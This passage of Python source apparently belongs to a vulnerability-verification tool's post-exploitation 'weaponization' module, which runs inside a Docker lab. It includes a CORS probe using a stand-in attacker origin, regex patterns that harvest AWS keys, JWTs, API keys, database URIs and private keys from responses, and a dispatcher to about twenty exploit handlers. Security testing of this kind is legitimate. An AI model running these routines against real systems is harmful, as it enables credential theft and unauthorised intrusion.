    ev = res.evidence
    _cors_ep = ev.get("endpoint") or "/api/user"
    _evil_origin = "https://evil-attacker.com"
    _step(step_fn, f"CORS post-exploit: probing {_cors_ep} with evil origin")

    _r = _send(boot, "GET", _cors_ep,
               headers={"Origin": _evil_origin})
    if _r is None:
        return {"technique": "not_applicable", "data": {}, "impact": "",
                "error": "no response to CORS probe"}

    _acao = _r.headers.get("Access-Control-Allow-Origin", "")
    _acac = _r.headers.get("Access-Control-Allow-Credentials", "")
    _body = (_r.text or "")

    if _acao == _evil_origin and "true" in _acac.lower():
        _step(step_fn, "[CORS] origin reflected + credentials=true — session hijack possible!")
        return {
            "technique": "cors_credential_theft",
            "data": {"acao": _acao, "acac": _acac,
                     "data_exposed": _body[:300]},
            "impact": (f"CORS: arbitrary origin reflected with credentials=true — "
                       f"attacker at {_evil_origin} can read authenticated responses"),
        }
    elif _acao in ("*", _evil_origin):
        return {
            "technique": "cors_data_exposure",
            "data": {"acao": _acao, "data_snippet": _body[:200]},
            "impact": f"CORS: Access-Control-Allow-Origin={_acao!r} allows cross-origin data reads",
        }
    return {"technique": "not_applicable", "data": {}, "impact": "",
            "error": f"CORS probe: ACAO={_acao!r} ACAC={_acac!r} — not exploitable"}


def _weaponize_info_disclosure(boot, res, step_fn) -> dict:
    """Extract high-value secrets from information disclosure responses."""
    ev = res.evidence
    _ep = ev.get("endpoint") or "/"
    _step(step_fn, f"Info disclosure post-exploit: scanning {_ep} for secrets")

    _r = _send(boot, "GET", _ep)
    _body = (_r.text or "") if _r else ""

    _SECRET_PATTERNS = {
        "aws_key": r"AKIA[0-9A-Z]{16}",
        "jwt_token": r"eyJ[a-zA-Z0-9_-]{20,}\.eyJ[a-zA-Z0-9_-]{20,}\.[a-zA-Z0-9_-]{20,}",
        "api_key": r"['\"]?(?:api[_-]?key|token|secret)['\"]?\s*[:=]\s*['\"]?([a-zA-Z0-9_\-]{16,})",
        "db_connection": r"(?:mysql|postgres|mongodb)://[^\s\"']+",
        "private_key": r"-----BEGIN (?:RSA |EC )?PRIVATE KEY-----",
        "password_hash": r"\$2[aby]\$[0-9]{2}\$[A-Za-z0-9./]{53}",
    }

    _found = {}
    for _name, _pat in _SECRET_PATTERNS.items():
        _m = re.search(_pat, _body, re.IGNORECASE)
        if _m:
            _found[_name] = _m.group(0)[:80]
            _step(step_fn, f"[info-disclosure] {_name} pattern matched!")

    if _found:
        return {
            "technique": "secret_exposure",
            "data": {"secrets": _found, "endpoint": _ep},
            "impact": (f"Secrets exposed at {_ep}: {', '.join(_found.keys())}"),
        }
    return {
        "technique": "generic_info_disclosure",
        "data": {"body_snippet": _body[:300], "endpoint": _ep},
        "impact": "Information disclosed — no high-value secret patterns matched",
    }


# Weaponization results for SOME techniques (currently only _weaponize_ssrf) carry an
# explicit `confidence` field distinguishing a hard, out-of-band-confirmed proof
# ("confirmed_real_request") from a weaker, response-shape-only signal
# ("metadata_shape_match_only"/"unconfirmed") -- see _weaponize_ssrf's module docstring.
# Techniques without this field (sqli/lfi/rce/...) don't make that distinction yet; callers
# must not penalize them for its absence, only respect it where a handler actually sets it.
WEAPONIZATION_WEAK_CONFIDENCE = frozenset({"metadata_shape_match_only", "unconfirmed"})


def weaponization_is_hard_proof(wep: Optional[dict]) -> bool:
    """True when a weaponization result dict counts as HARD PROOF for escalation/gating
    purposes (e.g. cve_agent.py's SanityGuy trigger and its weaponization-persistence gate).

    General and technique-agnostic, not SSRF-specific: first applies the same
    technique-not-in-(not_applicable/error/None/"") check every caller already used, then
    ADDITIONALLY downgrades a result whose `confidence` field (when present) marks it as a
    weak, response-shape-only signal rather than a real out-of-band-confirmed one. A handler
    that never sets `confidence` (sqli/lfi/rce/...) is evaluated purely on `technique`, exactly
    as every caller behaved before this helper existed -- so this never changes behavior for
    non-SSRF weaponization results, only prevents a weak SSRF probe from being conflated with a
    real confirmed callback at the two escalation gates in cve_agent.py."""
    if not isinstance(wep, dict) or not wep:
        return False
    if wep.get("technique") in ("not_applicable", "error", None, ""):
        return False
    _confidence = wep.get("confidence")
    if _confidence and _confidence in WEAPONIZATION_WEAK_CONFIDENCE:
        return False
    return True


def run_weaponization(boot, res, step: Optional[Callable] = None) -> dict:
    """
    Extend confirmed trigger to full impact using the live Docker lab session.

    Called from _finalize_lab() in wpverify.py BEFORE lab teardown.
    boot: _LabSession (has base_url, admin_sess, sub_sess)
    res: WpVerifyResult (evidence contains winning endpoint/param/payload)

    Returns dict with technique, data, impact — stored in res.evidence["weaponization"].
    Never raises.
    """
    try:
        if not getattr(res, "verified", False):
            return {"technique": "not_applicable", "data": {}, "impact": ""}
        if boot is None:
            return {"technique": "not_applicable", "data": {}, "impact": "",
                    "error": "no live lab session"}

        vuln_class = _infer_vuln_class(res)
        _step(step, f"starting post-verification weaponization (inferred class: {vuln_class!r})")

        if vuln_class == "sqli":
            return _weaponize_sqli(boot, res, step)
        elif vuln_class in ("lfi", "path_traversal", "arbitrary_file_read"):
            return _weaponize_lfi(boot, res, step)
        elif vuln_class == "ssti":
            return _weaponize_ssti(boot, res, step)
        elif vuln_class == "ssrf":
            return _weaponize_ssrf(boot, res, step)
        elif vuln_class == "prototype_pollution":
            return _weaponize_prototype_pollution(boot, res, step)
        elif vuln_class == "jwt_bypass":
            return _weaponize_jwt(boot, res, step)
        elif vuln_class in ("rce", "command_injection"):
            return _weaponize_rce(boot, res, step)
        elif vuln_class == "arbitrary_file_upload":
            return _weaponize_file_upload(boot, res, step)
        elif vuln_class == "auth_bypass":
            return _weaponize_auth_bypass(boot, res, step)
        elif vuln_class == "xxe":
            return _weaponize_xxe(boot, res, step)
        elif vuln_class == "nosql":
            return _weaponize_nosql(boot, res, step)
        elif vuln_class == "zip_slip":
            return _weaponize_zip_slip(boot, res, step)
        elif vuln_class == "el_injection":
            return _weaponize_el_injection(boot, res, step)
        elif vuln_class == "mass_assignment":
            return _weaponize_mass_assignment(boot, res, step)
        elif vuln_class == "race_condition":
            return _weaponize_race_condition(boot, res, step)
        elif vuln_class == "http_smuggling":
            return _weaponize_http_smuggling(boot, res, step)
        elif vuln_class == "xss":
            return _weaponize_xss(boot, res, step)
        elif vuln_class == "werkzeug_debug":
            return _weaponize_werkzeug_debug(boot, res, step)
        elif vuln_class == "cors":
            return _weaponize_cors(boot, res, step)
        elif vuln_class == "info_disclosure":
            return _weaponize_info_disclosure(boot, res, step)
        elif vuln_class == "jwt_confusion":
            return _weaponize_jwt_confusion(boot, res, step)
        else:
            _step(step, f"no weaponization defined for class {vuln_class!r} — skipping")
            return {"technique": "not_applicable", "data": {}, "impact": ""}
    except Exception as exc:
        return {"technique": "error", "data": {}, "impact": "",
                "error": f"weaponization exception: {type(exc).__name__}: {exc}"}
